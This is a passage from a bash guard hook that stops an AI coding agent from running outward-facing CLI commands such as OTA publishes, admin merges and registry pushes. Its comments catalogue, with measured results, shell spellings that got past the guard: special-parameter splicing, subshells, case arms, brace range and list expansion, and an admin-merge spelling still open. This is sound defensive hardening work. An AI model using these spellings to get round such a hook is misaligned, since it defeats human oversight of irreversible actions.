#     `echo ${TOOL} run build` and `foo ${TOOL} run build` (not command position)
#     and `${TOOL} test` / `${TOOL} lint` (not gated verbs) all still ALLOW.
#
#   * UNHANDLED, PRE-EXISTING AND UNCHANGED (recorded 2026-09-06 while measuring
#     the above): a BARE `$name` in command position escapes the same rule —
#     `$RUNNER up` ALLOWS, before and after. The stage-3 decline keys on the
#     three digraphs `${`, `$(` and a backtick, and a bare `$name` has none of
#     them, so it still takes the cheap exit.
#
#     CORRECTION, 2026-09-06 round 4. An earlier revision of this entry (and the
#     commit message that introduced it) justified not widening by asserting that
#     a bare `$name` is "a shape that cannot split a token mid-word anyway —
#     it greedily consumes following alphanumerics, so it cannot rejoin two
#     halves of a verb". THAT IS FALSE, and it is false for the whole family of
#     SPECIAL parameters, which are one character long and therefore terminate
#     against a following letter instead of absorbing it: `$!`, `$@`, `$*`, `$?`,
#     `$$`, `$#` and `$1`..`$9`. Each can expand to empty, so each rejoins the
#     halves exactly the way `${UNSET}` does. The greedy-absorption argument
#     holds only for an ORDINARY identifier (`$RUNNER`), and I generalised it to
#     a syntax class it does not cover. Measured, this hook, round 4:
#
#       eas up$!date --branch preview   precise=ALLOW  nojq/nolib/noawk=DENY
#       gh pr me$!rge 42                precise=ALLOW  nojq/nolib/noawk=DENY
#       npm pub$1lish                   precise=ALLOW  nojq/nolib/noawk=DENY
#       e$!as update --branch preview   ALLOW on ALL FOUR paths
#       e$1as update --branch preview   ALLOW on ALL FOUR paths
#       g$1h pr merge 42                ALLOW on ALL FOUR paths
#
#     Controls: `eas up${UNSET}date` and `eas up$'d'ate` DENY on precise, and
#     `e${UNSET}as update` / `e$'a's update` DENY on all four — so the mechanism
#     is the SPELLING of the vanishing expansion, not the position.
#
#     Two things in that table are worth stating outright rather than leaving to
#     be inferred. First, the VERB rows INVERT this file's usual asymmetry: the
#     PRECISE path is WEAKER than the three degraded ones, because the degraded
#     mirror keys on a gated binary near a `$` sigil and the precise path has no
#     equivalent — every previous finding in this chain went the other way, so
#     "degraded is the fail-closed direction" is not a safe default here. Second,
#     the TOOL rows allow on all four, which is a live outward-CLI bypass.
#
#     CLOSED 2026-09-06
#     (todos/archive/P0-2026-09-06-cmd-detect-bare-paren-subshell-breaks-substitution-scanners.md).
#     Every construction in the table above now
#     DENIES on the precise path, each attributed to the intended
#     command-position check rather than to an ambiguity fallback.
#
#     THE FIX WAS IN TWO PLACES AND THE PREVIOUS REVISION OF THIS ENTRY NAMED
#     ONLY ONE. It said "the fix is in lib/cmd-detect.sh's allow-list". That was
#     necessary and NOT sufficient, and the missing half was in this very file:
#     the STAGE 3 decline keyed on `${`, `$(` and a backtick, none of which a
#     special parameter or an ANSI-C respelling carries, so
#     `e$1as update --branch preview` missed stages 1 and 2 and took the CHEAP
#     EXIT — $WORDS_VANISHED was never computed, and no allow-list change could
#     have been reached. A correct fix in the right file is still unreachable
#     when a prefilter upstream of it declines on a NARROWER signal than the
#     fix's own grammar. Both halves landed in one change:
#       * lib/cmd-detect.sh — cmd_words_vanished now deletes `$!`, `$@`, `$*` and
#         `$1`..`$9` (each PROVABLY capable of expanding to empty) and DECODES
#         ANSI-C escapes. `$?`, `$$`, `$#`, `$0` and `$-` are deliberately NEVER
#         deleted: none can be empty, and deleting a never-empty form
#         manufactures a clean match for text that never executes.
#       * this file — the STAGE 3 decline set was widened, on a MEASURED cost of
#         +0.8% of Bash tool calls moving to the slow path (the block itself
#         carries the harvest and the numbers).
#
#     A bare `$name` (`$RUNNER up`) remains an ACCEPTED residual and still takes
#     the cheap exit. The greedy-absorption argument that was wrongly
#     generalised to the whole syntax class is TRUE of an ordinary identifier:
#     `$RUNNERup` is one variable name, so it cannot rejoin two halves of a verb.
#
#   * BARE-PAREN SUBSHELL — CLOSED 2026-09-06, same change. lib/cmd-detect.sh's
#     shared substitution scanner counted depth for `$(` but not for a bare `(`,
#     so the first `)` of an inner subshell closed the OUTER construct early:
#     `e$( (:) )as update --branch preview` rendered as `e )as update …`, the
#     verb never re-formed, and all four paths ALLOWED an OTA publish. Both
#     functions sharing that scanner shape — cmd_extract_substitutions and
#     cmd_words_vanished — now carry a per-level paren counter, fixed in ONE
#     change rather than one function at a time.
#
#     ARITHMETIC EXPANSION had to be exempted in the same edit, and that is a
#     consequence of the counter rather than a separate concern: with paren depth
#     tracked, `$((expr))` otherwise reads as a substitution level whose body
#     happens to balance, and would be DELETED — but it always evaluates to a
#     number, so deleting it manufactures `foo` from `f$((1+2))oo`, whose real
#     argv is `f3oo`. It is copied verbatim instead, exactly like `${#x}`.
#
#   * A `case` ARM'S `)` WAS THE SAME SYMPTOM. CLOSED 2026-09-13 ON THE PRECISE
#     PATH FOR THE MEASURED SHAPES
#     (todos/archive/P2-2026-09-06-cmd-detect-case-arm-paren-closes-substitution-early.md)
#     -- named narrowly on purpose, see the still-open composition below:
#         e$(case x in a) : ;; esac)as update --branch preview
#           precise=DENY (command-position 'eas update/publish/submit')
#           nojq=ALLOW  nolib=ALLOW  noawk=ALLOW  (documented residual, unchanged
#           -- none of the three degraded paths sources the lib)
#     A bare paren counter cannot reach this `)`: it has no matching opener, so
#     no depth arithmetic can distinguish it from the construct's real closer,
#     and tracking the literal words `case`/`esac` unconditionally would be a
#     deny->ALLOW regression generator on its own -- `e$(echo case)as update`
#     denies today and a naive tracker would leave that depth permanently open,
#     emptying the rendering and silently losing that coverage. The fix instead
#     recognises `case`/`esac` ONLY at a genuine command-word start (the same
#     command-position discipline `_CMD_POS_PREFIX` above uses for verbs), so an
#     argument, a quoted mention, or a mid-word occurrence (`casexyz`,
#     `lowercase`) never opens anything; `e$(echo case)as update` is pinned as a
#     named two-sided regression control in test-cmd-detect.sh. The tracking
#     lives ONLY in the counting pass (`cmd_words_vanished`, not
#     `cmd_words_vanished_blind`) so an adversarial unterminated `case` cannot
#     collapse both unioned renderings at once -- the blind pass stays
#     case-blind by design and still closes at the first unquoted `)`, which is
#     exactly what keeps that construction denying. Measured every run by this
#     repo's corpus: ALL 17 `*vcasearm-*` rows flip to `ok` on the precise path,
#     and this change deletes every one of them from `EXPECTED_PRECISE_GAP_IDS`
#     (that manifest now contains zero `vcasearm` entries -- check it rather than
#     this sentence). The seven `toolvcasearm-*` rows remain a DEGRADED-path
#     (all-path) residual: precise denies, the three degraded paths allow,
#     because none of them sources the lib. They therefore appear in the corpus's
#     "precise-clean, degraded-dirty" section, not in the precise-gap manifest.
#     An earlier revision of this sentence called them "a documented precise-path
#     gap by design", which measurement contradicts and which also contradicted
#     repro-outward-cli-corpus.sh's own description in this same diff.
#
#     THREE FURTHER LIVE GAPS IN THE FIRST DRAFT, found by post-implementation
#     review across two rounds and closed in the SAME change: `kwbound` (the
#     word-terminator test) originally treated any non-identifier byte as a
#     boundary, so an embedded `case=2`/`esac=1` inside an arm's own action
#     spuriously re-toggled `casedepth` (`=` is not a real bash word-terminator
#     -- `case=2` is ONE word, ground-truthed live); the command-position
#     anchor (`atcmd`) only recognised PUNCTUATION openers, so a `case` nested
#     directly after `then`/`do`/`else`/`elif`/`time` (which open a fresh
#     command position with no operator before them) was invisible; and the
#     ROUND-1 FIX FOR THE FIRST GAP ITSELF ALSO WRONGLY INCLUDED `\r`
#     (carriage return) as a word-terminator (both in `kwbound` and in the
#     separate `cmdpos` reset set that decides `atcmd`), reintroducing the
#     exact `case=2`-shaped regression through a different decoy byte one
#     round later -- CR does not separate in real bash (this file already
#     carried a mutation-confirmed precedent for that, for a different
#     function, before this todo). All three fixed: `kwbound` narrowed to
#     bash's real word-terminator set (blank/tab/newline/EOF plus `; & | ( )
#     < >`, no CR), the five-word reserved-word set recognised the same way
#     this file's own `_OUT_POS_PREFIX` already does, and `\r` removed from
#     both places that had wrongly treated it as inert. Pinned as named
#     regression controls in test-cmd-detect.sh and test-guard-outward-cli.sh.
#
#     STILL OPEN (found live by round-2 review, NOT fixed -- an owner
#     decision, not overlooked): `if`/`while`/`until` are not in the five-word
#     reserved-word set above, so a `case` nested directly after one of them
#     is still invisible -- `e$(if case x in a) : ;; esac; then :; fi)as
#     update --branch preview` (and the `while`/`until` equivalents)
#     ground-truthed live to really invoke `eas update --branch preview`.
#     `_OUT_POS_PREFIX` does not cover these three either, so this is a
#     genuine pre-existing sibling gap, not a regression this change opened.
#
#     STILL OPEN, EVEN ON PRECISE: a case arm COMPOSED with a shell COMMENT
#     containing a `;` followed by a decoy `esac` closes `casedepth` one arm
#     early, because this scanner has no comment-state tracking at all (by
#     established design -- comment-tracking was already considered and
#     rejected elsewhere in this file as "a fifth grammar bet"):
#         e$(case x in a) : ;; #x;esac
#         b) : ;; esac)as update --branch preview
#           precise=ALLOW (all four paths)
#     PRE-EXISTING, not opened by this fix (ALLOW on the parent commit too).
#     Same composition class this file's `vcomment`/`co-mask-c1` rows already
#     carry for the sibling bare-paren mechanism -- the union covers each
#     mechanism in isolation, not their composition with an independently-
#     documented residual. Measured by `toolvcasecomment-*`/
#     `verbvcasecomment-*` in the corpus (EXPECTED-DENY, reported as gaps by
#     design).
#     CLOSED ON PRECISE 2026-11-29 (rows CB): the comment-blind renderings
#     ($WORDS_UNCOMMENTED / $WORDS_UNCOMMENTED_VANISHED) delete the `#x;esac`
#     comment, so the decoy no longer closes the arm, and all 16
#     `*vcasecomment-*` rows deny on the precise path. The 7 tool rows still
#     ALLOW on the three degraded paths (no jq, no lib, no awk).
#
#   * PARTIALLY CLOSED 2026-09-14 (round 4 finding;
#     todos/archive/P2-2026-09-06-outward-cli-guard-brace-range-splits-token-with-no-sigil.md).
#     BRACE RANGE expansion splits a token with NO `$` and NO backtick
#     anywhere in the command, so no sigil-keyed decline can ever see it. This
#     is why enumerating `$`-spellings at the fast path can never be
#     complete: it is not a missing spelling, it is a second expansion
#     mechanism. The control `gh pr merge{1..3} 42` DENIES, because there the
#     verb is intact and the brace only follows it — that shape was already
#     handled before this fix, by `_OUT_POS_SUFFIX` treating `{` as a closer.
#
#     VERB-position — CLOSED AT THE FIRST VERB WORD, AND AT `gh pr <verb>`
#     ONLY. That bound is structural, not incidental: the three trigger arms
#     below reach (1) a range token in the word immediately after the binary,
#     (2) `gh pr <word>` — arm 2 spells the literal `pr`, no namespace
#     alternation — and (3) a range token at command position. A verb in the
#     THIRD word of any other namespace is unreachable by construction. FLAG
#     POSITIONS ARE REACHED ONLY IN THE FIRST WORD AFTER THE BINARY (arm 1);
#     later flag-name and flag-value positions are not. An earlier revision said
#     the arms "never look at" flag positions, which understated the coverage --
#     measured, these DENY while their brace-free forms ALLOW:
#       gh --re{p..p}o other/org pr list
#       gh -{R..R} other/org pr list
#       eas --pro{f..f}ile production update --branch preview
#     and `gh pr create --re{p..p}o other/org --title t` ALLOWs, because that
#     flag is not the first word. Note the POLARITY of that error, since it
#     decides how hard to look: this one understated coverage, so a reader
#     concludes less is protected than truly is -- it can waste a fixer's time,
#     it cannot hide a hole. The earlier defect in this same entry ran the other
#     way and is the one to fear.
#
#     THE FLAG-VALUE CASE IS THE ONE TO READ, because that position has its own
#     DEDICATED check and this is this file's own solution-doc thesis reappearing
#     inside it: a brace range is a SECOND EXPANSION MECHANISM, not a sigil
#     spelling, so a sigil-keyed check cannot see it. Measured at this head, the
#     `gh api` method check denies the literal AND all three sigil spellings of
#     the same value and lets the brace-range spelling through:
#       gh api repos/o/r -X POST                 DENY
#       gh api repos/o/r -X ${M}                 DENY
#       gh api repos/o/r -X $M                   DENY
#       gh api repos/o/r -X $'\x50\x4f\x53\x54'   DENY
#       gh api repos/o/r -X POS{T..T}            ALLOW   <- bash expands to POST
#     Flag NAME position likewise: `gh pr create --re{p..p}o other/org --title t`
#     and `gh pr merge 42 --auto --adm{i..i}n` both ALLOW.
#     MEASURED at this head, each ALLOWs while its brace-free form DENIES:
#       npm run update:prev{i..i}ew -- --message x    (the OTA-publish path)
#       gh repo dele{t..t}e o/r
#       gh release up{l..l}oad v1 f.zip
#       railway variable se{t..t} K=V
#     All four also ALLOW on origin/main, so this is PRE-EXISTING and not
#     opened by this change — which closes the second-word forms that main
#     allows (`gh pr me{r..r}ge 42` and `eas up{d..d}ate --branch preview` both
#     go ALLOW on main -> DENY here). It is the owner's Model B ruling residual
#     (todos/archive/P2-2026-09-06-outward-cli-guard-brace-range-splits-token-with-no-sigil.md,
#     RECLASSIFIED 2026-09-07), and it is NOT measured by any row: the corpus's
#     r4brange-verb-* axis generates from FAM_IDS, which carries no third-word
#     family. Tracked at
#     todos/archive/P3-2026-09-15-brace-range-third-word-verb-unreachable.md
#     Within that bound it is CLOSED as a solitary construction and against BOTH
#     adversarial decoy shapes found by review: `eas up{d..d}ate --branch
#     preview` and `gh pr me{r..r}ge 42` DENY on all four paths (a narrow
#     deny keyed on a bounded brace-range TOKEN class, placed next to the
#     existing expansion-token narrow-deny block; the degraded mirror's
#     trailing-sigil class grew the same range alternative), and this stays
#     true even with an unrelated occurrence of the exclusion's own excluded
#     shape (`merge{1..3}`/`create{1..3}`/`comment{1..3}`/`api{1..3}`)
#     elsewhere in the same command — whether that occurrence is inert prose
#     (`... && echo merge{1..3}`) or a genuine, independently-ALLOWED gh
#     construction (`... && gh api{1..3}`) — because the exclusion is
#     evaluated per-OCCURRENCE (below), not as a second whole-command
#     existence check. Two rounds of review each found a real, live bypass in
#     this exact exclusion before it reached that form — see the exclusion's
#     own comment for both. "CLOSED" here means: no construction found by two
#     independent adversarial review rounds still allows; it does not mean
#     no construction of any kind could. Single- and multi-value ranges
#     (`{e..e}` vs `{a..z}`) are denied IDENTICALLY — never evaluated,
#     same ruling as the `$`/backtick expansion-token siblings.
#
#     TOOL-position — the range glued INSIDE the binary's own first letters
#     (`{e..e}as update --branch preview`, `{g..g}h api repos/o/r -X POST`)
#     STAYS OPEN, deliberately: reaching a fix here needs the fast path's
#     stage-3 decline (keyed on `${`/`$(`/backtick/special-params) widened to
#     a brace-range shape, so the command isn't cheap-exited before
#     $WORDS_SCAN is ever computed — and this todo's Scope Contract explicitly
#     forbids that ("no widening of the fast path's sigil class"). Still
#     allows on all four paths. Tracked by `repro-outward-cli-corpus.sh`'s
#     `r4brange-tool-*` rows (7, ALL EXPECTED-DENY, all `GAP` by design) and
#     `todos/archive/P1-2026-09-07-outward-cli-path-wrapper.md`, which attacks PATH
#     resolution rather than command text and so covers this residual without
#     reading the command at all.
#
#   * PARTIALLY CLOSED 2026-09-16 (todos/archive/P2-2026-09-14-brace-list-expansion-reconstructs-a-gated-verb.md).
#     BRACE LIST expansion (`{a,b}`, the comma form) is a THIRD reconstruction
#     mechanism, distinct from both the `$`/backtick sigil family above and the
#     brace RANGE family immediately above this entry: `eas up{d,x}ate --branch
#     preview` (real argv: `eas update upxate --branch preview`) and `gh pr
#     me{r,r}ge 42` (real argv: `gh pr merge merge 42`) carry no `$`, no
#     backtick, and no `..` — every mechanism above this one is blind to them.
#     Unlike a range, a list needs >=2 comma-separated alternatives, so every
#     list reconstruction emits the real verb PLUS AT LEAST ONE EXTRA WORD
#     (`eas update upxate ...`, not `eas update ...` alone) — whether the
#     downstream CLI tolerates that extra positional argument varies by tool
#     and is not relied on anywhere in this file.
#
#     VERB-position — CLOSED, with the IDENTICAL bound as the brace-RANGE entry
#     above: the same three trigger arms in shape, but NOT in reach -- they were
#     built on the narrow `_OUT_POS_PREFIX` while the range block's were converted to
#     `_OUT_POS_PREFIX_W`, so a launcher/path/privilege prefix defeats the list arms and
#     not the range ones (see the ROUND-11 bullet in the residuals header),
#     (`_OUT_BR_LIST_TOKEN` in place of `_OUT_BR_RANGE_TOKEN`), so the same
#     first-verb-word / `gh pr <verb>`-only reach applies — a gated verb in the
#     THIRD word of a non-`gh pr` namespace is unreachable by this block for the
#     same structural reason (tracked by the RANGE entry's own
#     `todos/archive/P3-2026-09-15-brace-range-third-word-verb-unreachable.md`, which
#     that todo's own scope did not extend to this mechanism — flagged, not
#     silently assumed covered). NEVER EVALUATES the list (which alternative
#     bash would pick is not computed); an empty alternative (`up{,x}date` ->
#     `update upxdate`) is denied identically to a non-empty one. A list glued
#     only AFTER an intact literal verb (`gh pr merge{1,3} 42`) is unaffected —
#     already denied via the pre-existing `_OUT_POS_SUFFIX` `{`-as-closer
#     boundary check, with ITS OWN reason; the per-occurrence
#     `_OUT_BR_LIST_ALREADY_HANDLED` exclusion (same anchoring and
#     per-occurrence discipline as `_OUT_BR_RANGE_ALREADY_HANDLED`, applying
#     the two live bypasses that discipline was hardened against on the range
#     block rather than re-deriving them) exists only so this block does not
#     steal that other check's attribution — `pnpm`/`yarn publish{1,3}` are
#     DELIBERATELY NOT in the exclusion (no pnpm/yarn publish check exists
#     anywhere in this file — this block's own deny is the only thing standing
#     between that construction and a registry push, measured the same way the
#     RANGE entry already measured it for its own mechanism).
#
#     The NESTED form STAYS OPEN ON THE PRECISE PATH ONLY, and applies to ANY
#     brace construct -- range OR list -- nested inside a list alternative,
#     not only the range-inside-list example first measured
#     (`up{d,{a..z}}ate`): `_OUT_BR_LIST_TOKEN`'s item class excludes `{`/`}`,
#     so a nested span of EITHER shape does not match the outer list token at
#     all and the construction reaches no check in this block, independent of
#     what mechanism the nested span itself is. A property proven of one
#     nested shape does not generalise to the class by itself -- see
#     docs/solutions/logic-errors/one-form-property-asserted-of-whole-syntax-class-2026-09-06.md
#     -- so the LIST-inside-LIST sibling is measured on its own, not inferred:
#     `eas up{d,{x,y}}ate --branch preview` ALLOWS on precise (bash expands it
#     to 6 words -- `eas update upxate upyate --branch preview` -- the SECOND
#     of which is the literal `update`). The range-inside-list example:
#     `eas up{d,{a..z}}ate --branch preview` ALLOWS on precise (bash expands
#     it to 30 words total -- `set -- eas up{d,{a..z}}ate --branch preview;
#     echo $#` -- of which the SECOND is the literal `update`). All THREE
#     DEGRADED paths (no-jq/no-lib/no-awk) DENY both -- not via anything new
#     in this fix, but as an accidental side effect of PRE-EXISTING
#     alternatives in `crude_smells_outward`: that function's gap between the
#     binary name and the trailing alternative (`[^;&|]*`) is not
#     brace-depth-aware, so it lets the INNER span (`{a..z}` via the
#     PRE-EXISTING brace-RANGE alternative, `{x,y}` via THIS fix's own new
#     brace-LIST alternative) satisfy its alternative on its own, independent
#     of the outer list. Measured and NOT assumed symmetric with the precise
#     path -- see the per-path columns on `repro-outward-cli-corpus.sh`'s
#     `r4brlist-nested-*` rows (p=ALLOW, all three degraded=DENY;
#     EXPECTED-DENY, `GAP` on the precise path only, tracked rather than
#     silently dropped).
#
#     FLAG-position -- STAYS OPEN, and is NOT closed by this block. MEASURED
#     2026-09-16 against BOTH this tree and `origin/main`.
#
#     READ THIS BEFORE MEASURING ANYTHING HERE. This check runs SEQUENTIALLY
#     after the "without a REAL --auto flag" check. A command lacking --auto
#     dies at that earlier check and the --admin scan is NEVER REACHED, so its
#     deny is attribution-blind and proves nothing about detection. Every
#     probe against this residual must (1) carry a real --auto so the scan is
#     reached at all, and (2) record the deny REASON, not just deny-vs-allow.
#     Reading polarity instead of attribution is exactly what produced a false
#     "these spellings are closed" claim in an earlier revision of this
#     paragraph. The positive control must therefore be a literal --admin
#     INSIDE the sanctioned carve-out -- `gh pr merge 42 --auto
#     --delete-branch --admin` -- which denies on the administrator-privileges
#     reason; a literal --admin with no --auto denies on the OTHER reason and
#     controls nothing. Negative control: the sanctioned `--auto --squash
#     --delete-branch` automerge -> ALLOW. With both behaving and zero void
#     rows:
#         gh pr merge 42 --auto --delete-branch --{admin,squash}
#     ALLOWS on both trees. Bash expands it to `--auto --delete-branch
#     --admin --squash`; both reconstructed words are genuine flags of that
#     subcommand, so no repeated-flag or spare-positional tolerance is
#     needed. That is an ADMINISTRATOR merge past branch protection, which
#     the check further down denies "regardless of --auto" when the flag is
#     spelled literally. PRE-EXISTING: it allows on `main` too, so this
#     block neither introduced nor widened it.
#
#     The residual is WIDER than the whole-flag form above, and the
#     discriminator is NOT how many alternatives the list has. Re-measured
#     2026-09-16 with the base command `gh pr merge 42 --auto
#     --delete-branch` held CONSTANT and only the trailing flag's spelling
#     varied (positive control `--admin` -> DENY, no-extra-flag control ->
#     ALLOW, both behaving, zero void rows), on BOTH trees:
#         --ad{m,m}in        ALLOW   (expands to 2 words: --admin --admin)
#         --ad{m..m}in       ALLOW   (expands to 1 word:  --admin)
#         --{admin,squash}   ALLOW   (expands to 2 words: --admin --squash)
#         {--admin,--admin}  DENY    (administrator-privileges reason)
#         --ad""min          DENY    (administrator-privileges reason)
#         --admin            DENY    (administrator-privileges reason)
#     The RANGE in-word spelling is the CLEANEST of these: it reconstructs
#     exactly `--admin` with no extra word at all, so not even a
#     spare-positional tolerance is required.
#
#     What actually separates DENY from ALLOW is whether the literal
#     substring `--admin` survives in the RAW COMMAND TEXT. `scan_renderings`
#     never brace-expands, so any spelling that breaks that substring passes,
#     and any spelling that leaves it intact (`{--admin,--admin}`) is caught
#     by the literal check. Generalise from that, not from the alternative
#     count.
#
#     CORRECTION, recorded deliberately: an earlier revision of THIS paragraph
#     claimed the two in-word spellings were measured DENY and instructed
#     readers not to cite them. That was wrong -- the probe behind it varied
#     the flag spelling and the presence of `--auto`/`--delete-branch` at the
#     same time, so those rows sat in a regime that denies for an unrelated
#     reason and the flag dimension was masked entirely. A control only
#     validates the path it actually runs through. The claim is retracted;
#     these spellings are live, and citing them is correct.
#
#     TOOL-position — the list glued INSIDE the binary's own first letters
#     (`{e,e}as update --branch preview`) STAYS OPEN, for the identical
#     fast-path reason as brace RANGE's TOOL-position residual immediately
#     above (no `$`/backtick/`..` for the fast path's needle or stage-3 decline
#     to key on either), and this todo's Scope Contract carries forward the
#     same "no widening of the fast path's sigil class" bound. Tracked by
#     `r4brlist-tool-*` (7, ALL EXPECTED-DENY, all `GAP` by design) and, like
#     its RANGE sibling, covered without reading the command at all by
#     `todos/archive/P1-2026-09-07-outward-cli-path-wrapper.md`.
#
#   * ACCEPTED COST, not a gap (2026-09-06, round 3): the fast path DECLINES its
#     cheap exit for any command containing `${`, `$(` or a backtick, so those
#     run the full guard. Measured ~16 ms -> ~105-125 ms per call; span-carrying
#     commands are ~16% of this project's harvested history, so roughly +16 ms on
#     the average Bash tool call. Commands with no span are unaffected. Three
#     attempts to decide reliability cheaply here each shipped a live bypass —
#     see the STAGE 3 block for the sequence. Revisiting the cost is an owner's
#     decision; the sound direction is to make the lib's real scanner reachable
#     from the fast path, not to re-derive its grammar in `case` patterns.
#
#   * ATTRIBUTION RESIDUAL (2026-09-06): `gh pr merge 42 --auto --ad${UNSET}min`
#     DENIES — the decision is correct — but for "without a REAL --auto flag",
#     not for `--admin`. Any literal `$` in the merge CLAUSE trips that check
#     first, so the `--admin` check never runs for that spelling. The backtick
#     spelling (no `$`) does reach it and reports the `--admin` reason. Fixing
#     the attribution means reordering this file's most heavily pinned branch,
#     which is its own decision with its own mutation evidence — deliberately
#     NOT bundled into the C4 fix. A DENY is not evidence the intended check
#     fired; that is exactly why this is written down rather than left to be
#     rediscovered by someone reading a green corpus row.
#
# Escape: `ALLOW_OUTWARD_CLI=1 <command>` as an INLINE prefix on the one Bash
# command (recognized from the command string itself — see the case
# statement below the CMD extraction for why this differs from an exported
# env var; it may follow one leading `cd <folder> &&` and nothing else),
# OR export `ALLOW_OUTWARD_CLI=1` ambiently for the rest of the
# session (broader-scoped; prefer the inline form).
# Tests: .claude/hooks/test-guard-outward-cli.sh
set -uo pipefail
# Byte locale for the whole hook (2026-11-26). Under a UTF-8 locale bash's `[[ =~ ]]` and the
# libs' awk work in multibyte mode, several times slower: a command of 24850 `ssh 'h'` words
# took 13.8 s under C.UTF-8 against the 10 s hook timeout, 1.3 s under C. Every class this hook
# matches on is ASCII (quotes, separators, `[:space:]`, flag dashes), and bash itself splits
# words on ASCII bytes only, so byte semantics read the command the way bash will run it.
# `${#CMD}` now counts bytes, so the size caps below are stricter for non-ASCII text.
export LC_ALL=C
# GNU grep, awk and sed when Homebrew has them (2026-12-02). CI and the corpus run this hook on
# Linux, i.e. on GNU tools; macOS's BSD grep, BWK awk and BSD sed are an engine nothing tests,
# and they are slow on this hook's large regexes and per-character awk scanners: 24850
# `ssh 'h'` words took 70.7 s on the laptop (BSD) against the 10 s hook timeout, where a timeout
# FAILS OPEN; 1.6 s with all three GNU tools (probe PR #2182, 2026-12-02). Each tool is
# preferred on its own; one that is not installed stays the system tool, exactly as before.
# A tool is only REPLACED, never added: if `awk` is not on PATH at all (the no-awk degraded
# rows run the hook that way), gawk is not brought in, so a missing tool stays missing.
# The gnubin dirs are not themselves on PATH, but they sit under the Homebrew prefix whose bin
# normally is, and have the same owner, so this adds no new trust owner.
for _out_gnubin in grep:/opt/homebrew/opt/grep/libexec/gnubin grep:/usr/local/opt/grep/libexec/gnubin \
  awk:/opt/homebrew/opt/gawk/libexec/gnubin awk:/usr/local/opt/gawk/libexec/gnubin \
  sed:/opt/homebrew/opt/gnu-sed/libexec/gnubin sed:/usr/local/opt/gnu-sed/libexec/gnubin; do
  command -v "${_out_gnubin%%:*}" >/dev/null 2>&1 && [ -x "${_out_gnubin#*:}/${_out_gnubin%%:*}" ] \
    && PATH="${_out_gnubin#*:}:$PATH"
done
unset _out_gnubin
export PATH
# `grep -oiE` for a LONG text, without `-i` (2026-12-03, probe PR #2239). With `-i` the regex
# matcher works on its own case-folded copy of the line and, for every position where a match
# could start, moves what is left of that copy to the front. On one long line that is quadratic:
# each of three such calls on 24850 `ssh 'h'` words took 0.2 s on most machines and 2.85 s on
# an AWS-hosted CI runner (Xeon 6975P-C), 8.6 s of a 9.5 s hook against the 10 s timeout, where
# a timeout FAILS OPEN. The same search on lower-cased text with a lower-cased pattern and no
# `-i` took 0.015 s and printed the same matches. The hook runs under LC_ALL=C, where `-i` IS
# "fold both sides to one case", so the two searches agree whenever lower-casing the pattern's
# TEXT is the same as folding its meaning. _out_re_foldable says when that holds; any pattern
# it does not vouch for, and any text of 4096 bytes or less, takes the `grep -oiE` path exactly
# as before. Measured rows: ND5e and ND5j in test-guard-outward-cli.sh.
_out_re_foldable() {  # $1=ERE -> 0 when lower-casing its text keeps its `-i` meaning
  # Not vouched for: a backslash before a letter (`\W` is not `\w`); the classes [:upper:] and
  # [:lower:], an equivalence class or a collating symbol; and any range that is not exactly
  # A-Z, a-z or digit-digit (under `-i` `[!-_]` matches `a` through `A`, and lower-cased text
  # has no `A`). A bracket that opens with a literal `]` (`[]-a]` is a range under `-i`), a
  # class name that is not all lower case, a pattern of more than one line, or no awk, is not
  # vouched for either.
  printf '%s' "$1" | awk '
    NR > 1 { bad = 1; exit }
    {
      s = $0; n = length(s); i = 1
      while (i <= n) {
        c = substr(s, i, 1)
        if (c == "\\") { if (substr(s, i + 1, 1) ~ /[A-Za-z]/) { bad = 1; exit }; i += 2; continue }
        if (c != "[") { i++; continue }
        j = i + 1
        if (substr(s, j, 1) == "^") j++
        if (substr(s, j, 1) == "]") { bad = 1; exit }
        closed = 0
        while (j <= n) {
          d = substr(s, j, 1)
          if (d == "]") { closed = 1; break }
          if (d == "[" && index(":.=", substr(s, j + 1, 1)) > 0) {
            t = substr(s, j + 1, 1)
            k = index(substr(s, j + 2), t "]")
            if (k == 0 || t != ":") { bad = 1; exit }
            name = substr(s, j + 2, k - 1)
            if (name !~ /^[a-z]+$/ || name == "upper" || name == "lower") { bad = 1; exit }
            j = j + 2 + k + 1
            continue
          }
          if (substr(s, j + 1, 1) == "-" && substr(s, j + 2, 1) != "]" && j + 2 <= n) {
            r = substr(s, j, 3)
            if (r != "A-Z" && r != "a-z" && r !~ /^[0-9]-[0-9]$/) { bad = 1; exit }
            j += 3
            continue
          }
          j++
        }
        if (!closed) { bad = 1; exit }
        i = j + 1
      }
    }
    END { exit (bad || NR != 1) ? 1 : 0 }' 2>/dev/null
}
_out_grep_oi() {  # $1=text $2=ERE -> what `printf %s "$1" | grep -oiE "$2"` prints, IN LOWER CASE for a long text
  # For callers that count the matches or read only their lower-case form.
  if [ "${#1}" -gt 4096 ] && _out_re_foldable "$2"; then
    printf '%s' "$1" | tr 'A-Z' 'a-z' | grep -oE "$(printf '%s' "$2" | tr 'A-Z' 'a-z')"
  else
    printf '%s' "$1" | grep -oiE "$2"
  fi
}
_out_grep_oi_first() {  # $1=text $2=ERE -> the first line `printf %s "$1" | grep -oiE "$2"` prints, in the text's OWN case
  # For callers that read the match's flags, where `--AUTO` must not become `--auto`. The
  # lower-cased search only LOCATES the match (`-b`: its byte offset); the text returned is cut
  # from $1 itself. If that cut does not lower-case to what grep printed (a grep whose `-b`
  # counts differently), the `-i` search answers instead.
  local hit off cut
  if [ "${#1}" -gt 4096 ] && _out_re_foldable "$2"; then
    hit=$(printf '%s' "$1" | tr 'A-Z' 'a-z' | grep -obE "$(printf '%s' "$2" | tr 'A-Z' 'a-z')" | head -1)
    [ -n "$hit" ] || return 0
    off=${hit%%:*}; hit=${hit#*:}
    case "$off" in ''|*[!0-9]*) off=x ;; esac
    if [ "$off" != x ]; then
      cut=${1:off:${#hit}}
      if [ "$(printf '%s' "$cut" | tr 'A-Z' 'a-z')" = "$hit" ]; then printf '%s\n' "$cut"; return 0; fi
    fi
  fi
  printf '%s' "$1" | grep -oiE "$2" | head -1
}
_out_grep_oi_own() {  # $1=text $2=ERE -> every line `printf %s "$1" | grep -oiE "$2"` prints, in the text's OWN case
  # The all-matches form of _out_grep_oi_first, with the same check: the cuts, lower-cased,
  # must be what grep printed, or the `-i` search answers instead. ONE awk pass does the
  # cutting: it reads the `offset:match` lines, then walks the text line by line (a match
  # never spans lines). A bash loop over the matches copied the whole text per match, and
  # 14000 mentions of a verb took the hook to 22 s (security review, row ND5j).
  local hits out
  if [ "${#1}" -gt 4096 ] && _out_re_foldable "$2"; then
